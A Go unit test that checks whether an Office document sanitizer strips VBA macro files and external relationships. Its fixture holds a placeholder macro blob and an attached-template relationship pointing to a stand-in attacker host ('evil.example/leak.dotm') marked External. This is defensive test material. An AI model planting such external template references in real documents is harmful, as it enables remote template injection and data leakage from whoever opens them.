package media

import (
	"archive/zip"
	"bytes"
	"io"
	"strings"
	"testing"
)

func TestSanitizeOfficeZIPStripsMacrosAndExternalRels(t *testing.T) {
	var in bytes.Buffer
	zw := zip.NewWriter(&in)

	addEntry := func(name, content string) {
		fw, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = fw.Write([]byte(content))
	}

	addEntry("[Content_Types].xml", `<Types/>`)
	addEntry("word/document.xml", `<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>`)
	addEntry("word/vbaProject.bin", "FAKE_MACRO_PAYLOAD")
	addEntry("word/_rels/document.xml.rels", `<Relationships>
		<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
		<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/leak.dotm" TargetMode="External"/>
	</Relationships>`)
	_ = zw.Close()

	cleaned, err := SanitizeOfficeZIP(in.Bytes())
	if err != nil {
		t.Fatalf("SanitizeOfficeZIP failed: %v", err)
	}

	zr, err := zip.NewReader(bytes.NewReader(cleaned), int64(len(cleaned)))
	if err != nil {
		t.Fatal(err)
	}
	foundDoc := false
	for _, f := range zr.File {
		if strings.Contains(strings.ToLower(f.Name), "vbaproject.bin") {
			t.Fatalf("expected vbaProject.bin stripped")
		}
		if f.Name == "word/document.xml" {
			foundDoc = true
		}
		if f.Name == "word/_rels/document.xml.rels" {
			rc, _ := f.Open()
			b, _ := io.ReadAll(rc)
			_ = rc.Close()
			if bytes.Contains(b, []byte("evil.example")) || bytes.Contains(b, []byte(`TargetMode="External"`)) {
				t.Fatalf("expected External relationship stripped, got:\n%s", string(b))
			}
			if !bytes.Contains(b, []byte("styles.xml")) {
				t.Fatalf("expected internal relationship preserved")
			}
		}
	}
	if !foundDoc {
		t.Fatalf("expected word/document.xml preserved")
	}
}
